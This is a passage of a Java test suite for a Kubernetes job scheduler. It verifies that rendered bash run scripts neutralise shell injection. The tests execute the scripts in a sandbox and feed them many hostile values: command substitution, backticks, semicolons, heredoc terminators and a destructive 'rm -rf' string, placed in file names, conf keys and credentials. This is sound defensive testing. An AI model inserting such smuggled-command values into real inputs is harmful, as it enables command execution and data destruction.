package graal.systems.system.scheduler.k8s;

/*-
 * #%L
 * Graal Platform
 * %%
 * Copyright (C) 2024 GraalSystems
 * SPDX-License-Identifier: Apache-2.0
 * #L%
 */

import freemarker.template.TemplateModelException;
import graal.systems.common.FreemarkerRenderer;
import graal.systems.common.freemarker.ShellQuoteTemplateModel;
import graal.systems.system.AirflowOptions;
import graal.systems.system.BashOptions;
import graal.systems.system.BeamOptions;
import graal.systems.system.DatabaseMigrationOptions;
import graal.systems.system.DbtOptions;
import graal.systems.system.FileLibrary;
import graal.systems.system.FlinkOptions;
import graal.systems.system.Job;
import graal.systems.system.JobRun;
import graal.systems.system.KnimeOptions;
import graal.systems.system.MxnetOptions;
import graal.systems.system.Options;
import graal.systems.system.PythonOptions;
import graal.systems.system.PytorchOptions;
import graal.systems.system.RayOptions;
import graal.systems.system.ResolvedLibrary;
import graal.systems.system.SASOptions;
import graal.systems.system.SparkOptions;
import graal.systems.system.TensorflowOptions;
import graal.systems.system.XgboostOptions;
import graal.systems.system.DaskOptions;
import graal.systems.system.FlinkClusterSpec;
import graal.systems.system.HiveOptions;
import graal.systems.system.JvmOptions;
import graal.systems.system.PulsarJobOptions;
import graal.systems.system.SqoopOptions;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.MethodSource;
import org.yaml.snakeyaml.LoaderOptions;
import org.yaml.snakeyaml.Yaml;
import org.yaml.snakeyaml.constructor.SafeConstructor;

import java.io.IOException;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.ArrayList;
import java.util.Collections;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.Optional;
import java.util.TreeMap;
import java.util.concurrent.TimeUnit;
import java.util.function.Consumer;
import java.util.function.Function;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import java.util.stream.Stream;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;
import static org.junit.jupiter.api.Assumptions.assumeTrue;

/**
 * SEC-5 "Shell injection" (gap registry, closed on 2026-10-06): no value from the
 * user — job or run parameter, file name, module, class, option, conf,
 * environment variable, SAS program, low-code mode — is interpreted by the shell of the
 * scripts the scheduler renders.
 *
 * <h2>The proof: we EXECUTE the rendered script</h2>
 * <p>Each template is rendered with hostile payloads ({@code $(…)}, backticks, {@code ;},
 * apostrophes, quotes, newlines, an {@code EOF} line, carriage return, U+2028…), read back
 * from the YAML of its ConfigMap (or of its init container) as Kubernetes would read it, then
 * executed by {@code bash} in a sandbox:</p>
 * <ul>
 *   <li>empty {@code PATH}: no external command is run. {@code command_not_found_handle}
 *       RECORDS each call (name and arguments, one by one, in a separate file) instead of
 *       executing it, and prints {@code graal-output} on its output; the commands
 *       with absolute paths (spark-submit, flink, knime) are functions that do the same;</li>
 *   <li>each payload calls {@code graal_pwned}, a function that writes a witness: if a payload
 *       were interpreted — even in a subshell —, the witness would exist;</li>
 *   <li>{@code /workspace} and {@code /tmp/} are redirected into a temporary folder of the test
 *       (no write outside it).</li>
 * </ul>
 * <p>We then check that the witness does not exist, AND that each payload arrives intact, as ONE single
 * argument, at the command that was to receive it (python3, spark-submit, git…): a normal
 * value therefore keeps its behavior.</p>
 */
class ShellInjectionTemplatesTest {

    private static final Path BASH = Path.of("/bin/bash");

    /** Payloads that all call {@code graal_pwned} if the shell interprets them. */
    static final List<String> PAYLOADS = List.of(
            "$(graal_pwned)",
            "`graal_pwned`",
            "; graal_pwned; #",
            "' ; graal_pwned ; '",
            "\" ; graal_pwned ; \"",
            "x\ngraal_pwned\nEOF\ngraal_pwned",
            "x\r\ngraal_pwned",
            "| graal_pwned",
            "&& graal_pwned",
            "${IFS}graal_pwned",
            "a'b\"c$d`e\\f",
            "x graal_pwned y",
            "; rm -rf ./sec5-victim #",
            "-- --help $(graal_pwned)");

    static final List<String> RUN_PARAMETERS = List.of("run-$(graal_pwned)", "run '\\'' $(graal_pwned)");
    static final String FILE = "main $(graal_pwned) 'x'.py";
    static final String MODULE = "pipeline.m$(graal_pwned)";
    /** The replayed pod environment (index of an indexed Job, pod IP), set in the model by one case. */
    static final String SANDBOX_ENV = "sec5SandboxEnv";

    private final FreemarkerRenderer renderer = new FreemarkerRenderer(Optional.empty());

    // --- shq, alone -----------------------------------------------------------------------------

    @Test
    @DisplayName("shq: apostrophes in the common case, $'…' as soon as a control character appears, NUL refused")
    void quoteIsSingleQuotedOrAnsiC() throws Exception {
        assertThat(ShellQuoteTemplateModel.quote("arg0")).isEqualTo("'arg0'");
        assertThat(ShellQuoteTemplateModel.quote("")).isEqualTo("''");
        assertThat(ShellQuoteTemplateModel.quote("it's")).isEqualTo("'it'\\''s'");
        assertThat(ShellQuoteTemplateModel.quote("$(id)`id`;|&")).isEqualTo("'$(id)`id`;|&'");
        assertThat(ShellQuoteTemplateModel.quote("a\nb'c\\d")).isEqualTo("$'a\\x0Ab\\'c\\\\d'");
        assertThat(ShellQuoteTemplateModel.quote("a b")).isEqualTo("$'a\\xE2\\x80\\xA8b'");
        for (String payload : PAYLOADS) {
            assertThat(ShellQuoteTemplateModel.quote(payload)).as(payload)
                    .doesNotContain("\n").doesNotContain("\r").doesNotContain(" ").doesNotContain(" ");
        }
        assertThatThrownBy(() -> ShellQuoteTemplateModel.quote("a\0b")).isInstanceOf(TemplateModelException.class);
    }

    @Test
    @DisplayName("shq: bash reads back every payload byte for byte, as a single argument, without executing anything")
    void bashReadsBackEveryPayloadVerbatim(@TempDir Path dir) throws Exception {
        assumeTrue(Files.isExecutable(BASH), "bash absent");
        StringBuilder script = new StringBuilder("graal_args");
        for (String payload : PAYLOADS) {
            script.append(' ').append(ShellQuoteTemplateModel.quote(payload));
        }
        Sandbox sandbox = Sandbox.run(dir, script.toString(), Map.of());
        sandbox.assertNothingInjected();
        assertThat(sandbox.records("GRAAL_ARGS")).containsExactlyElementsOf(PAYLOADS);
    }

    // --- the run.sh scripts, rendered then executed ----------------------------------------------

    record Case(String name, String template, Function<Path, Map<String, Object>> model, Consumer<Sandbox> expectations) {
        @Override
        public String toString() {
            return name;
        }
    }

    static Stream<Case> runScripts() {
        List<String> parameters = new ArrayList<>(PAYLOADS);
        parameters.addAll(RUN_PARAMETERS);
        List<Case> cases = new ArrayList<>();

        cases.add(new Case("python (file)", "python.run.sh.yaml.ftl", dir -> {
            PythonOptions o = (PythonOptions) TemplateModels.options("python");
            o.setFile(FILE);
            return model(o);
        }, s -> s.assertCall("python3", List.of(), "/workspace/" + FILE, parameters)));

        cases.add(new Case("python (module)", "python.run.sh.yaml.ftl", dir -> {
            PythonOptions o = (PythonOptions) TemplateModels.options("python");
            o.setFile(null);
            o.setModule(MODULE);
            return model(o);
        }, s -> s.assertCall("python3", concat(List.of("-m", MODULE), parameters), null, List.of())));

        cases.add(new Case("bash", "bash.run.sh.yaml.ftl", dir -> {
            BashOptions o = (BashOptions) TemplateModels.options("bash");
            // `lines` IS the job's code: it passes its arguments to graal_args, which records them.
            o.setLines(List.of("graal_args \"$@\""));
            return model(o);
        }, s -> assertThat(s.records("GRAAL_ARGS")).containsExactlyElementsOf(parameters)));

        cases.add(new Case("bash (heredoc in the command)", "bash.run.sh.yaml.ftl", dir -> {
            BashOptions o = (BashOptions) TemplateModels.options("bash");
            // A heredoc only ends on its terminator in COLUMN 0: indented by the template, these lines never
            // ended ("here-document delimited by end-of-file", dev/smoke/mlflow-k3d.py, 2026-11-08).
            o.setLines(List.of("IFS= read -r -d '' TEXT <<'END' || true", "  keeps its indentation $(graal_pwned)", "END",
                    "graal_args \"${TEXT%$'\\n'}\""));
            return model(o);
        }, s -> assertThat(s.records("GRAAL_ARGS")).containsExactly("  keeps its indentation $(graal_pwned)")));

        cases.add(new Case("airflow", "airflow.run.sh.yaml.ftl", dir -> {
            AirflowOptions o = (AirflowOptions) TemplateModels.options("airflow");
            o.setDagId("dag $(graal_pwned) ; graal_pwned");
            return model(o);
        }, s -> {
            // Lot L05: dag.test() in the pod; the identifier and the parameters arrive as arguments.
            s.assertCall("airflow", List.of("db", "migrate"), null, List.of());
            s.assertCall("python3", List.of(), "graal_airflow_test.py", concat(List.of("dag $(graal_pwned) ; graal_pwned"), parameters));
        }));

        cases.add(new Case("iceberg-migration", "iceberg-migration.run.sh.yaml.ftl", dir -> {
            Map<String, Object> root = jvmModel(TemplateModels.options("iceberg-migration"));
            // A plan and a conf that validation would refuse, set DIRECTLY: the template must hold on its own.
            Map<String, Object> model = new java.util.LinkedHashMap<>();
            model.put("conf", Map.of("spark.hadoop.hive.metastore.uris", "thrift://h:9083$(graal_pwned)"));
            model.put("plan", "{\"action\":\"copy\",\"tables\":[\"a.b'$(graal_pwned)'\"]}");
            root.put(IcebergMigrationSources.MODEL, model);
            return root;
        }, s -> s.assertCall("/opt/spark/bin/spark-submit", List.of(), "/tmp/graal-iceberg-migration/iceberg_migration.py",
                List.of("{\"action\":\"copy\",\"tables\":[\"a.b'$(graal_pwned)'\"]}"))));

        cases.add(new Case("kafka-mirror", "kafka-mirror.run.sh.yaml.ftl", dir -> {
            Map<String, Object> root = jvmModel(TemplateModels.options("kafka-mirror"));
            try {
                Files.createDirectories(dir.resolve("tmp/graal-mirror"));
                Path secrets = dir.resolve("workspace/secrets/unseal.properties");
                Files.createDirectories(secrets.getParent());
                Files.writeString(secrets, "KAFKA_SRC_PASSWORD=p$(graal_pwned)`graal_pwned`\n", StandardCharsets.UTF_8);
            } catch (IOException e) {
                throw new java.io.UncheckedIOException(e);
            }
            // Lines and a user that validation would refuse, set DIRECTLY: the template must hold on its own.
            Map<String, Object> model = new java.util.LinkedHashMap<>();
            model.put("lines", List.of("source.bootstrap.servers=k1:9092$(graal_pwned)", "x=`graal_pwned`"));
            model.put("sasl", List.of(Map.of("alias", "source", "mechanism", "SCRAM-SHA-512", "username", "u' ; graal_pwned ; '",
                    "passwordEnv", "KAFKA_SRC_PASSWORD")));
            model.put("destinations", List.of());
            model.put("durationSeconds", 120);
            root.put(KafkaMirrorSources.MODEL, model);
            return root;
        }, s -> {
            s.assertCall("timeout", List.of("120", "/opt/kafka/bin/connect-mirror-maker.sh"), "graal-mirror/mm2.properties", List.of());
            assertThat(s.file("tmp/graal-mirror/mm2.properties"))
                    .contains("source.bootstrap.servers=k1:9092$(graal_pwned)\nx=`graal_pwned`\n")
                    .contains("source.sasl.jaas.config=org.apache.kafka.common.security.scram.ScramLoginModule required"
                            + " username=\"u' ; graal_pwned ; '\" password=\"p$(graal_pwned)`graal_pwned`\";");
        }));

        cases.add(new Case("compare", "compare.run.sh.yaml.ftl", dir -> {
            Map<String, Object> root = jvmModel(TemplateModels.options("compare"));
            // A plan and a conf that validation would refuse, set DIRECTLY: the template must hold on its own.
            Map<String, Object> model = new java.util.LinkedHashMap<>();
            model.put("conf", Map.of("spark.hadoop.hive.metastore.uris", "thrift://h:9083$(graal_pwned)"));
            model.put("plan", "{\"left\":{\"kind\":\"hive\",\"table\":\"a'$(graal_pwned)'\"}}");
            root.put(CompareSources.MODEL, model);
            return root;
        }, s -> s.assertCall("/opt/spark/bin/spark-submit", List.of(), "/tmp/graal-compare/compare.py",
                List.of("{\"left\":{\"kind\":\"hive\",\"table\":\"a'$(graal_pwned)'\"}}"))));

        cases.add(new Case("hdfs-copy", "hdfs-copy.run.sh.yaml.ftl", dir -> {
            Map<String, Object> root = jvmModel(TemplateModels.options("hdfs-copy"));
            // Values that validation would refuse, set DIRECTLY in the model: the template must hold on its own.
            Map<String, Object> model = new java.util.LinkedHashMap<>();
            model.put("pairs", List.of(Map.of("source", "hdfs://nn:8020/a'$(graal_pwned)'", "destination", "s3a://lac/b`graal_pwned`")));
            model.put("overwrite", false);
            model.put("verify", true);
            model.put("maps", 3);
            model.put("user", "etl$(graal_pwned)");
            model.put("conf", Map.of());
            root.put(HdfsCopySources.MODEL, model);
            return root;
        }, s -> {
            s.assertCall("/opt/hadoop/bin/hadoop", List.of("distcp", "-Dmapreduce.framework.name=local", "-m", "3", "-update", "-skipcrccheck",
                    "hdfs://nn:8020/a'$(graal_pwned)'", "s3a://lac/b`graal_pwned`"), null, List.of());
            assertThat(s.stdout).contains("GRAAL_RUN_RESULTS {\"exit_code\":1");
        }));

        cases.add(new Case("hadoop-assess", "hadoop-assess.run.sh.yaml.ftl", dir -> {
            Map<String, Object> root = model(TemplateModels.options("hadoop-assess"));
            // The configuration is a graal-api document, but it carries paths written by the user.
            root.put(HadoopAssessSources.MODEL, "{\"hdfs_paths\":[\"/a'$(graal_pwned)'\",\"/b`graal_pwned`\"],\"sources\":{}}");
            return root;
        }, s -> {
            s.assertCall("python3", List.of("-m", "graal_hadoop_assess"), "/tmp/graal-hadoop-assess.json", List.of());
            // The configuration arrives byte for byte: neither $(…) nor `…` were interpreted.
            assertThat(s.file("tmp/graal-hadoop-assess.json"))
                    .isEqualTo("{\"hdfs_paths\":[\"/a'$(graal_pwned)'\",\"/b`graal_pwned`\"],\"sources\":{}}");
        }));

        // ADR 0048: distributed training. The replayed pod is that of a WORKER running the module
        // (MXNet: index 2, indexes 0 and 1 are the scheduler and the ps-lite server).
        for (String type : List.of("mxnet", "pytorch", "tensorflow", "xgboost")) {
            cases.add(new Case(type, type + ".run.sh.yaml.ftl", dir -> {
                Options o = TemplateModels.options(type);
                switch (o) {
                    case MxnetOptions m -> m.setModule(MODULE);
                    case PytorchOptions p -> p.setModule(MODULE);
                    case TensorflowOptions t -> t.setModule(MODULE);
                    case XgboostOptions x -> x.setModule(MODULE);
                    default -> throw new IllegalStateException(type);
                }
                Map<String, Object> root = model(o);
                root.put(SANDBOX_ENV, Map.of("JOB_COMPLETION_INDEX", type.equals("mxnet") ? "2" : "1", "POD_IP", "10.42.0.7"));
                return root;
            }, s -> s.assertCall(type.equals("pytorch") ? "torchrun" : "python3", concat(List.of("-m", MODULE), parameters), null, List.of())));
        }

        cases.add(new Case("dask", "dask.run.sh.yaml.ftl", dir -> {
            DaskOptions o = (DaskOptions) TemplateModels.options("dask");
            o.setFile(FILE);
            o.setModuleName(MODULE);
            o.setFunctionName("f$(graal_pwned)");
            return model(o);
        }, s -> s.assertCall("python3", List.of(), "/tmp/graal_dask_run.py", parameters)));

        cases.add(new Case("ray", "ray.run.sh.yaml.ftl", dir -> {
            RayOptions o = (RayOptions) TemplateModels.options("ray");
            o.setModuleName(MODULE);
            return model(o);
        }, s -> s.assertCall("python3", concat(List.of("-m", MODULE), parameters), null, List.of())));

        cases.add(new Case("dbt", "dbt.run.sh.yaml.ftl", dir -> {
            DbtOptions o = (DbtOptions) TemplateModels.options("dbt");
            o.setCommand("run test");
            o.setProfile("/workspace/profiles");
            o.setTarget("dev $(graal_pwned)");
            write(dir.resolve("workspace/profiles/profiles.yml"), "graal: {}\n");
            return model(o);
        }, s -> {
            s.assertCall("dbt", concat(List.of("--no-use-colors", "run", "--project-dir"), List.of()), null, List.of());
            s.assertCall("dbt", List.of("--target", "dev $(graal_pwned)"), null, parameters);
            s.assertCall("dbt", List.of("test"), null, List.of());
        }));

        // ADR 0110: dlt pulled from git. The repository cloned by git-clone is simulated (/workspace/repo/.git); module, file,
        // directories and parameters are hostile (DltPrograms would refuse them, shq neutralizes them anyway).
        for (boolean module : List.of(true, false)) {
            cases.add(new Case(module ? "dlt (module)" : "dlt (file)", "dlt.run.sh.yaml.ftl", dir -> {
                graal.systems.system.DltOptions o = (graal.systems.system.DltOptions) TemplateModels.options("dlt-git");
                o.setModule(module ? MODULE : null);
                o.setFile(module ? null : FILE);
                o.setProjectDir("extract $(graal_pwned)");
                o.setPythonPath("src';graal_pwned;'");
                o.setPipelineName("p$(graal_pwned)");
                o.setParameters(List.of("--since", "$(graal_pwned)"));
                write(dir.resolve("workspace/repo/.git/HEAD"), "ref: refs/heads/main\n");
                Map<String, Object> root = model(o);
                // the run's hostile parameters are set AFTER prepared(): the dlt model rereads them, like preDlt
                root.put(DltRunModel.MODEL, DltRunModel.model((Job) root.get("job"), (JobRun) root.get("run"), true,
                        "registry.example.com/graal-runtime/dlt:test"));
                return root;
            }, s -> {
                List<String> arguments = concat(List.of("--since", "$(graal_pwned)"), parameters);
                if (module) {
                    s.assertCall("python", concat(List.of("-m", MODULE), arguments), null, List.of());
                } else {
                    s.assertCall("python", List.of(FILE), null, arguments);
                }
                s.assertCall("python3", List.of("-I"), "graal-results.py", List.of());
                s.assertCall("python3", List.of("-I"), "graal-openlineage.py", List.of());
            }));
        }

        // project_dir (2026-10-21): the project is in the customer's image, no library.
        cases.add(new Case("dbt (project in the image)", "dbt.run.sh.yaml.ftl", dir -> {
            DbtOptions o = (DbtOptions) TemplateModels.options("dbt");
            o.setCommand("build");
            o.setProjectDir("/workspace/image/app/transform");
            o.setProfile("profiles");
            o.setTarget("dev $(graal_pwned)");
            write(dir.resolve("workspace/image/app/transform/dbt_project.yml"), "name: c360\n");
            write(dir.resolve("workspace/image/app/transform/profiles/profiles.yml"), "graal: {}\n");
            return model(o);
        }, s -> {
            s.assertCall("dbt", List.of("--no-use-colors", "build", "--project-dir"), null, List.of());
            s.assertCall("dbt", List.of("--target", "dev $(graal_pwned)"), null, parameters);
        }));

        // ADR 0118: dbt pulled from git. The cloned repository is simulated; hostile folders and target (DbtGit would
        // refuse them).
        cases.add(new Case("dbt (git)", "dbt.run.sh.yaml.ftl", dir -> {
            DbtOptions o = (DbtOptions) TemplateModels.options("dbt-git");
            o.setProjectDir("transform $(graal_pwned)");
            o.setProfile("profiles `graal_pwned`");
            o.setTarget("dev $(graal_pwned)");
            write(dir.resolve("workspace/repo/.git/HEAD"), "ref: refs/heads/main\n");
            write(dir.resolve("workspace/repo/transform $(graal_pwned)/dbt_project.yml"), "name: c360\n");
            write(dir.resolve("workspace/repo/profiles `graal_pwned`/profiles.yml"), "graal: {}\n");
            return model(o);
        }, s -> {
            s.assertCall("dbt", List.of("--no-use-colors", "build", "--project-dir"), null, List.of());
            s.assertCall("dbt", List.of("--target", "dev $(graal_pwned)"), null, parameters);
        }));

        // ADR 0118: dbmate pulled from git; hostile paths set in the model (DbmatePrograms would refuse them).
        cases.add(new Case("dbmate (git)", "dbmate.run.sh.yaml.ftl", dir -> {
            graal.systems.system.DbmateOptions o = (graal.systems.system.DbmateOptions) TemplateModels.options("dbmate-git");
            o.setMigrationsDir("db $(graal_pwned)/migrations");
            o.setAfter("scripts/apply $(graal_pwned).py");
            o.setPythonPath("scripts`graal_pwned`");
            write(dir.resolve("workspace/repo/.git/HEAD"), "ref: refs/heads/main\n");
            write(dir.resolve("workspace/repo/db $(graal_pwned)/migrations/001.sql"), "-- migrate:up\n");
            Map<String, Object> root = model(o);
            root.put(SANDBOX_ENV, Map.of("DATABASE_URL", "postgresql://u@h/db"));
            return root;
        }, s -> {
            s.assertCall("dbmate", List.of("--env-file", "/dev/null", "--migrations-dir"), "db $(graal_pwned)/migrations",
                    List.of("--no-dump-schema", "up"));
            s.assertCall("python3", List.of("scripts/apply $(graal_pwned).py"), null, List.of());
        }));

        cases.add(new Case("spark", "spark.run.sh.yaml.ftl", dir -> {
            SparkOptions o = (SparkOptions) TemplateModels.options("spark");
            o.setMainClassName("fr.example.Main$(graal_pwned)");
            o.setConf(new TreeMap<>(Map.of("spark.graal.probe", "v' ; graal_pwned ; '\n$(graal_pwned)",
                    "spark.kubernetes.$(graal_pwned)", "ignoree")));
            o.setLibraries(List.of("org.example:lib:1$(graal_pwned)"));
            Map<String, Object> root = model(o);
            root.put("main_file", resolved(FILE));
            root.put("py_files", List.of(resolved("dep $(graal_pwned).zip")));
            return root;
        }, s -> {
            s.assertCall("/opt/spark/bin/spark-submit", List.of("--class", "fr.example.Main$(graal_pwned)"), null, List.of());
            s.assertCall("/opt/spark/bin/spark-submit", List.of("--conf", "spark.graal.probe=v' ; graal_pwned ; '\n$(graal_pwned)"), null, List.of());
            s.assertCall("/opt/spark/bin/spark-submit", List.of("--packages", "org.example:lib:1$(graal_pwned)"), null, List.of());
            s.assertCall("/opt/spark/bin/spark-submit", List.of(), "/workspace/" + FILE, parameters);
            s.assertCall("/opt/spark/bin/spark-submit", List.of("--py-files"), "/workspace/dep $(graal_pwned).zip", List.of());
            assertThat(s.stdout).contains("conf ignored (not applicable in a single pod): spark.kubernetes.$(graal_pwned)\n");
        }));

        // ADR 0105, lot H9: OpenLineage lineage. The file's events are DATA (the run writes them):
        // reprinted as is, 20 at most, none executed; a 2 MiB line, a START, a COMPLETE without dataset are
        // discarded. User listener rendered as a single --conf (image without the jar: theirs only); a user's
        // spark.openlineage.* key is reserved to the platform.
        cases.add(new Case("spark (lineage, hostile events)", "spark.run.sh.yaml.ftl", dir -> {
            SparkOptions o = (SparkOptions) TemplateModels.options("spark");
            o.setConf(new TreeMap<>(Map.of("spark.extraListeners", " fr.example.L$(graal_pwned) ,",
                    "spark.openlineage.transport.type", "http")));
            Path events = dir.resolve("tmp/graal-lineage/events.jsonl");
            StringBuilder lines = new StringBuilder();
            lines.append("{\"eventType\":\"COMPLETE\",\"outputs\":[{\"name\":\"").append("x".repeat(2 * 1024 * 1024)).append("\"}]}\n");
            lines.append("{\"eventType\":\"START\",\"outputs\":[{\"name\":\"t\"}]}\n");
            lines.append("{\"eventType\":\"COMPLETE\",\"inputs\":[],\"outputs\":[]}\n");
            for (int i = 0; i < 50; i++) {
                lines.append("{\"eventType\":\"COMPLETE\",\"inputs\":[{\"name\":\"$(graal_pwned)`graal_pwned`").append(i)
                        .append("\"}],\"outputs\":[{\"name\":\"t'; graal_pwned; '\"}]}\n");
            }
            try {
                Files.createDirectories(events.getParent());
                Files.writeString(events, lines);
            } catch (IOException e) {
                throw new java.io.UncheckedIOException(e);
            }
            Map<String, Object> root = model(o);
            root.put("main_file", resolved(FILE));
            return root;
        }, s -> {
            s.assertCall("/opt/spark/bin/spark-submit", List.of("--conf", "spark.extraListeners=fr.example.L$(graal_pwned)"), null, List.of());
            List<String> reprinted = s.stdout.lines().filter(l -> l.startsWith("GRAAL_OPENLINEAGE ")).toList();
            assertThat(reprinted).hasSize(20);
            assertThat(reprinted.getFirst()).isEqualTo("GRAAL_OPENLINEAGE {\"eventType\":\"COMPLETE\",\"inputs\":[{\"name\":"
                    + "\"$(graal_pwned)`graal_pwned`0\"}],\"outputs\":[{\"name\":\"t'; graal_pwned; '\"}]}");
            assertThat(s.stdout).contains("spark.openlineage.transport.type").contains("OpenLineage lineage: 20 event(s) reprinted");
        }));

        cases.add(new Case("flink", "flink.run.sh.yaml.ftl", dir -> {
            FlinkOptions o = (FlinkOptions) TemplateModels.options("flink");
            o.setMainClassName("fr.example.Pipeline$(graal_pwned)");
            o.setConf(new TreeMap<>(Map.of(
                    "pipeline.name", "2\" ; graal_pwned ; \"\n$(graal_pwned)",
                    "kubernetes.$(graal_pwned)", "x")));
            Map<String, Object> root = model(o);
            root.put("main_file", resolved(FILE));
            root.put("libraries", List.of(resolved("dep $(graal_pwned).jar")));
            root.put("localRuntime", LocalRuntimeMode.model(o, TemplateModels.instanceTypes()));
            return root;
        }, s -> {
            s.assertCall("/opt/flink/bin/flink", List.of("-Dpipeline.name=2\" ; graal_pwned ; \"\n$(graal_pwned)"), null, List.of());
            s.assertCall("/opt/flink/bin/flink", List.of("-C"), "/workspace/dep $(graal_pwned).jar", List.of());
            s.assertCall("/opt/flink/bin/flink", List.of("-c", "fr.example.Pipeline$(graal_pwned)"), "/workspace/" + FILE, parameters);
            assertThat(s.stdout).contains("conf ignored (not applicable in a single pod): kubernetes.$(graal_pwned)\n");
        }));

        // Lot L04 (2026-10-10): the JVM, streaming and Hadoop types. Class, properties, paths, topics, Sqoop
        // line, HiveQL: each arrives intact, as ONE argument, at the command that was to receive it.
        Map<String, String> hostileProperties = new TreeMap<>(Map.of(
                "graal.probe", "v' ; graal_pwned ; '\n$(graal_pwned)",
                "key $(graal_pwned)", "`graal_pwned`"));
        for (String type : List.of("spring-batch", "spring-cloud-data-flow", "akka-data-pipeline")) {
            cases.add(new Case(type, "jvm.run.sh.yaml.ftl", dir -> {
                JvmOptions o = (JvmOptions) TemplateModels.options(type);
                o.setMainClassName("fr.example.Main$(graal_pwned)");
                o.setProperties(hostileProperties);
                Map<String, Object> root = jvmModel(o);
                return root;
            }, s -> {
                s.assertCall("java", List.of(), "-Dgraal.probe=v' ; graal_pwned ; '\n$(graal_pwned)", List.of());
                s.assertCall("java", List.of(), "-Dkey $(graal_pwned)=`graal_pwned`", List.of());
                s.assertCall("java", List.of(), "fr.example.Main$(graal_pwned)", parameters);
                s.assertCall("java", List.of(), "/workspace/app/dep $(graal_pwned).jar", List.of());
            }));
        }
        cases.add(new Case("beam (DirectRunner)", "jvm.run.sh.yaml.ftl", dir -> {
            JvmOptions o = (JvmOptions) TemplateModels.options("beam");
            o.setMainClassName("fr.example.Pipeline$(graal_pwned)");
            return jvmModel(o);
        }, s -> s.assertCall("java", List.of(), "fr.example.Pipeline$(graal_pwned)",
                concat(List.of("--runner=DirectRunner", "--targetParallelism=2"), parameters))));
        cases.add(new Case("beam (FlinkRunner, cluster du run)", "jvm.run.sh.yaml.ftl", dir -> {
            JvmOptions o = (JvmOptions) TemplateModels.options("beam-flink");
            o.setMainClassName("fr.example.Pipeline$(graal_pwned)");
            Map<String, Object> root = jvmModel(o);
            // The cluster "answers": its overview is already there (curl is recorded, not run).
            writeOverview(dir, 2);
            return root;
        }, s -> s.assertCall("java", List.of(), "fr.example.Pipeline$(graal_pwned)",
                concat(List.of("--runner=FlinkRunner", "--flinkMaster=fjm-runkey:8081", "--parallelism=8"), parameters))));
        // §3.22 (2026-11-09): Beam PYTHON. Hostile file, module and parameters arrive intact, as ONE argument, at python3.
        cases.add(new Case("beam python (file, DirectRunner)", "beam-python.run.sh.yaml.ftl", dir -> {
            BeamOptions o = (BeamOptions) TemplateModels.options("beam-python");
            o.setFile(FILE);
            return model(o);
        }, s -> s.assertCall("python3", List.of(), "/workspace/" + FILE,
                concat(List.of("--runner=DirectRunner", "--direct_num_workers=2", "--direct_running_mode=multi_processing"), parameters))));
        cases.add(new Case("beam python (module, FlinkRunner, cluster du run)", "beam-python.run.sh.yaml.ftl", dir -> {
            BeamOptions o = (BeamOptions) TemplateModels.options("beam-python-flink");
            o.setFile(null);
            o.setModule(MODULE);
            Map<String, Object> root = model(o);
            writeOverview(dir, 2);
            // The job server jar that the beam-python image preloads (BEAM_FLINK_JOB_SERVER_JAR).
            Path jar = dir.resolve("job-server $(graal_pwned).jar");
            try {
                Files.writeString(jar, "jar", StandardCharsets.UTF_8);
            } catch (IOException e) {
                throw new java.io.UncheckedIOException(e);
            }
            root.put(SANDBOX_ENV, Map.of("BEAM_FLINK_JOB_SERVER_JAR", jar.toString()));
            // 2026-11-10: the uploaded packages go to the TaskManagers. Hostile names; a wheel uploaded twice
            // (/workspace and /workspace/files) and a "built" wheel of the same name go only ONCE.
            write(dir.resolve("workspace/dep $(graal_pwned).whl"), "wheel");
            write(dir.resolve("workspace/files/dep $(graal_pwned).whl"), "wheel");
            write(dir.resolve("workspace/files/tool'x'`graal_pwned`.whl"), "wheel");
            write(dir.resolve("workspace/lib $(graal_pwned).tar.gz"), "sdist");
            write(dir.resolve("workspace/setup.py"), "from setuptools import setup\n");
            write(dir.resolve("workspace/requirements.txt"), "graal-absent==1\n");
            // pip3 is recorded, not run: the wheels it would have built are placed in advance.
            write(dir.resolve("tmp/graal-beam-wheels/built $(graal_pwned).whl"), "wheel");
            write(dir.resolve("tmp/graal-beam-wheels/dep $(graal_pwned).whl"), "wheel");
            return root;
        }, s -> {
            String ws = s.dir.resolve("workspace").toString();
            String built = s.dir.resolve("tmp") + "/graal-beam-wheels";
            List<String> wheel = List.of("wheel", "-q", "--no-cache-dir", "--disable-pip-version-check", "--no-deps",
                    "--no-build-isolation", "--no-index", "-w", built);
            s.assertCall("pip3", wheel, null, List.of(ws + "/lib $(graal_pwned).tar.gz"));
            s.assertCall("pip3", wheel, null, List.of(ws));
            s.assertCall("pip3", List.of("install", "-q", "--no-cache-dir", "--disable-pip-version-check", "--no-index",
                    "--no-deps", "--upgrade", "--target", s.dir.resolve("tmp") + "/graal-pylib"), null,
                    List.of(built + "/built $(graal_pwned).whl", built + "/dep $(graal_pwned).whl"));
            s.assertCall("python3", List.of("-m", MODULE), null, concat(List.of("--runner=FlinkRunner",
                    "--flink_master=fjm-runkey:8081", "--parallelism=8",
                    "--flink_job_server_jar=" + s.dir.resolve("job-server $(graal_pwned).jar"), "--flink_submit_uber_jar",
                    "--environment_type=PROCESS",
                    "--environment_config={\"command\":\"/opt/apache/beam/boot\",\"env\":{\"PIP_NO_INDEX\":\"1\",\"PIP_FIND_LINKS\":\""
                            + s.dir.resolve("tmp") + "/staged\"}}",
                    "--extra_package=" + ws + "/dep $(graal_pwned).whl",
                    "--extra_package=" + ws + "/files/tool'x'`graal_pwned`.whl",
                    "--extra_package=" + built + "/built $(graal_pwned).whl"), parameters));
            assertThat(s.stdout).contains("TaskManagers: 3 package(s) sent")
                    .contains(ws + "/requirements.txt: for the driver only.");
        }));
        cases.add(new Case("beam python (FlinkRunner, no package uploaded)", "beam-python.run.sh.yaml.ftl", dir -> {
            BeamOptions o = (BeamOptions) TemplateModels.options("beam-python-flink");
            Map<String, Object> root = model(o);
            writeOverview(dir, 2);
            Path jar = dir.resolve("job-server.jar");
            write(jar, "jar");
            root.put(SANDBOX_ENV, Map.of("BEAM_FLINK_JOB_SERVER_JAR", jar.toString()));
            return root;
        }, s -> {
            assertThat(s.calls.stream().filter(c -> c.getFirst().equals("pip3") && c.contains("wheel")).toList())
                    .as("no build without sdist or setup.py").isEmpty();
